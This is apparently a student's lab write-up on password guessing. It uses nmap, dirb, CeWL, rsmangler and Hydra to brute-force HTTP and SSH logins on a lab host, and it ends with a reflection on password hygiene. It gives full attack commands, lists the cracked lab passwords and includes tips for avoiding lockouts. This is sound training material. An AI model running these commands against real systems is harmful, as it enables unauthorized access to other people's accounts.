# Lab 5.1: Password Guessing and Cracking

## Scenario

10.0.5.21 hosts a website with staff bios that can be used for information gathering. The goal is to use that information to guess passwords for a protected directory and SSH accounts.

---

## Reconnaissance

Used nmap to identify open services on the target:

```bash
nmap --top-ports 100 10.0.5.21
nmap -sV -p 22,80 10.0.5.21
```

Found two open ports:
- Port 22: OpenSSH 8.0
- Port 80: Apache httpd 2.4.37

Used dirb to find hidden directories (recursion turned off):

```bash
dirb http://10.0.5.21 -r
```

Found a protected `/admin/` directory that required a login.

---

## Gathering Wordlists with CeWL

CeWL is a tool that crawls websites and generates custom wordlists from the words found on the page. I used it to scrape the bio pages of each staff member.

```bash
cewl -w frodowords.txt -m 3 -d 1 http://10.0.5.21/bios/frodo/
cewl -w bilbowords.txt -m 3 -d 1 http://10.0.5.21/bios/bilbo/
cewl -w samwisewords.txt -m 3 -d 1 http://10.0.5.21/bios/samwise/
cewl -w pippinwords.txt -m 3 -d 1 http://10.0.5.21/bios/pippin/
```

- `-m 3` sets minimum word length to 3 characters
- `-d 1` limits crawl depth to just the page specified
- `-w` writes the output to a file

After collecting the words, I filtered out common lowercase words that wouldn't likely be passwords, keeping proper nouns, location names, and capitalized words:

```bash
grep -v -E '^[a-z]+$' frodowords.txt > frodo_filtered.txt
```

---

## Mangling Wordlists with rsmangler

rsmangler takes a wordlist and creates variations by adding numbers, special characters, leet speak, capitalization changes, and more. This is useful because people often use a real word as the base of their password and modify it slightly.

```bash
rsmangler --max 12 --min 9 --file frodo_filtered.txt --output frodo_mangled.txt
rsmangler --max 12 --min 9 --file samwisewords.txt --output sam_mangled.txt
rsmangler --max 12 --min 9 --file pippinwords.txt --output pippin_mangled.txt
rsmangler --max 12 --min 9 --file bilbowords.txt --output bilbo_mangled.txt
```

- `--min` and `--max` control password length range
- This keeps the list focused and under ~1,500 entries

Checked line counts to make sure lists weren't too large:

```bash
wc -l *_mangled.txt
```

---

## HTTP Password Guessing with Hydra

Hydra is a fast login cracker that supports many protocols. I used it against the `/admin/` directory with each staff member's first name as the username.

**Important:** Always end the URL path with `/` or Hydra can give false positives.

```bash
hydra -l frodo -P frodo_mangled.txt "http-get://10.0.5.21/admin/"
hydra -l samwise -P sam_mangled.txt "http-get://10.0.5.21/admin/"
hydra -l bilbo -P bilbo_mangled.txt "http-get://10.0.5.21/admin/"
hydra -l pippin -P pippin_mangled.txt "http-get://10.0.5.21/admin/"
```

### Results

| Username | Password Found |
|----------|---------------|
| frodo | 1Brandywine |
| samwise | RosieRosie |
| bilbo | Rivendell107 |
| pippin | 28Peregrin |

**Issue I ran into:** My initial samwise run returned 0 results because my wordlist didn't have the right base words. I went back to the bio page, identified better words, re-ran CeWL and rsmangler, and found it on the second attempt.

---

## SSH Password Guessing with Hydra

SSH accounts use the format `first.lastname`. Note: Pippin is a nickname — the real first name is Peregrin, so the SSH username is `peregrin.took`.

```bash
hydra -l frodo.baggins -P frodo_mangled.txt 10.0.5.21 -t 4 ssh
hydra -l samwise.gamgee -P sam_mangled.txt 10.0.5.21 -t 4 ssh
hydra -l bilbo.baggins -P bilbo_mangled.txt 10.0.5.21 -t 4 ssh
hydra -l peregrin.took -P pippin_mangled.txt 10.0.5.21 -t 4 ssh
```

- `-t 4` limits threads to 4 — SSH tears down sessions after too many failures so keeping threads low avoids getting blocked

**Issue I ran into:** SSH was slower than HTTP and I hit some failed runs because my wordlists didn't include the right variations. Had to go back, add new base words, and remangle. The SSH passwords were different from the web passwords so I couldn't reuse the same lists directly.

---

## Tool Notes

### CeWL
- Great for target-specific wordlists based on content from the victim's own website
- Use `-d 1` to stay on a single page and `-m 3` to keep words meaningful
- Filter the output with grep to remove common words before mangling

### rsmangler
- Very effective for creating password variations from a short base list
- Use `--min` and `--max` to control size and keep the list manageable
- Without length limits the output can be enormous and slow down attacks

### Hydra
- Fast and supports tons of protocols (HTTP, SSH, FTP, etc.)
- Always validate found passwords manually — false positives can happen with HTTP
- For SSH use `-t 4` to avoid triggering lockouts
- Syntax differences matter: HTTP needs the full URL path with trailing `/`, SSH just needs the IP

---

## Deliverable 8: Reflection

**Are your own passwords guessable?**  
Some of my older ones definitely are. I've used things based on names and places I know, which is exactly the kind of thing CeWL and rsmangler would catch.

**Are they repeated over multiple systems and services?**  
Honestly yes I've reused passwords across accounts which is a bad habit this lab made very obvious.

**Are they included in lists such as rockyou?**  
Some of my simpler older passwords probably are. After seeing how fast Hydra runs through a list, that's a scary thought.

**How can you improve your password tradecraft?**  
Use a password manager and generate long, random passwords for every account. Never base a password on a real word or name.

**What are you doing right?**  
I do use longer passwords now and I've started using some special characters. Going forward I'll use a password manager to make sure every password is unique and random.


